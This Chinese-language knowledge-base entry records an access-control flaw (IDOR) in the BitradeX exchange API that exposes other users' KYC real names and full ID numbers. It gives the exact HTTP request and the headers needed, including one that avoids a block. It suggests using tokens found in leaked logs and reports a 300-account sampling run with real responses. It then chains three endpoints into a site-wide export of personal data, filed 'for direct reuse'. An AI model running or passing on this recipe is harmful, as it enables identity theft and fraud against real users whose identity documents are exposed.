# BitradeX /v1/user/auth 任意 uid 读取 KYC 实名与完整证件号（IDOR）

## 归类
对象绑定校验缺失（IDOR / broken access control）→ 知识库归类 unauthorized。
与同族条目 `/v1/user/detail?id=`（手机/邮箱泄露）同后端、同缺陷模式，但本端点泄露的是 KYC 实名 + 完整证件号，单独留档以便直接复用。

## 前置条件
1. 任意普通用户（accountLevel=1）未过期 Bearer accessToken（来源可以是自注册账号，也可以是公开对象存储日志包里捡到的 token）。
2. 请求头：
   - `Authorization: Bearer <token>`
   - `token: <同一 token>`（建议带，部分路径校验）
   - `check_agent: app_traffic`
   - `device: app`
   - `lang: en`
   - 建议 iPhone UA
   - 不需要 `user-id` / `account-id` / `sys-user-id`
3. 直连 `https://app.bitradex.mobi`（`app.bitradex.ai`、`www.bitradex.ai` 为同一后端，路径与响应模板一致）。本机有代理时必须 `trust_env=False` / `--noproxy '*'`。

## 原始请求
```http
GET /v1/user/auth?id=78174269033 HTTP/1.1
Host: app.bitradex.mobi
Authorization: Bearer <普通用户token>
token: <同一token>
check_agent: app_traffic
device: app
lang: en
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148
```

## 实测响应（已脱敏）
```json
{"realName":"玲*","cardId":"4515****160","initialAuth":2,"realAuth":2,"authLevel":1,"userName":"..."}
```
同一 token 换第二个 uid：
```json
{"realName":"PARKHYEYOON","cardId":"2015****501","realAuth":2,"authLevel":1,"userName":"..."}
```
两者均与调用者无任何关系。原始响应中 `realName` 为完整真实姓名、`cardId` 为完整证件号，无任何 `*` 掩码；此处仅为入库脱敏。

## 判定链（IDOR 必做对照）
| # | 请求 | 结果 | 说明 |
|---|---|---|---|
| 1 | 本人 token 读他人 uid 78174269033 | 200，业务 JSON，含 realName+cardId | 越权成立 |
| 2 | 同一 token 读另一他人 uid 70701775588 | 200，实名人/证件号随之变化 | 排除静态默认值，可枚举 |
| 3 | 去掉 Authorization 读同一 uid | `{"code":401,"msg":"Token expire."}` | 仅校验登录态，缺陷在归属不校验 |
| 4 | 换第二枚普通用户 token 读同一 uid | 响应与 #1 一致 | 与调用者身份无关 |
| 5 | 不存在的 uid | HTTP 200 空体 | 阴性对照，不是接口失效 |

## 批量抽样（本次证据）
- 对 300 个随机他人 uid 逐个 GET，300/300 返回 HTTP 200 业务 JSON，29 条含完整 realName + cardId（约 9.7%）。
- 未实名用户同样返回业务 JSON，只是 realName/cardId 为空，需按字段非空统计命中。
- 产物 `detail300.jsonl`（217,539 B）。
- 建议限速 ≥3s/请求，抽样量控制在数百条以内（只读、不落全量）。

## 与其他端点的组合链
- `GET /v1/invite/public/invite/getUidsByPid?pid=<uid>`：仅校验登录态，一次返回该节点伞下全量 uid（实测单次数十万），是 uid 采集原语。
- `GET /v1/user/detail?id=<uid>`：同一缺陷，回明文手机号/邮箱（见条目 bitradex-app-v1-user-detail-idor-any-uid-pii）。
- `GET /v1/user/getUserInfoByIds/{uid1,uid2,...}`：单请求 ≤50 uid，批量回 userName/regTime。
- 组合：取全量 uid → detail 补联系方式 → auth 补实名与证件号，即全站 KYC PII 导出。
- uid 为 11 位数字且连续，可分片遍历。

## 常见失败原因
- `401 Token expire.`：token 缺失或过期（不是权限不足）。
- `200` 空体：uid 不存在。
- `403 pls use vpn to access`：漏 `check_agent` 头。
- TLS/连接失败：走了本机代理，需 `--noproxy '*'` 或 `trust_env=False`。
- realName/cardId 为空：该用户未完成 KYC，换 uid。

## 影响
任意注册用户即可按 uid 遍历读取他人完整 KYC 实名与证件号，属高敏感个人身份信息泄露（可用于身份冒用、社工、撞库），且与 detail/invite 端点组合后可规模化导出全站用户 PII。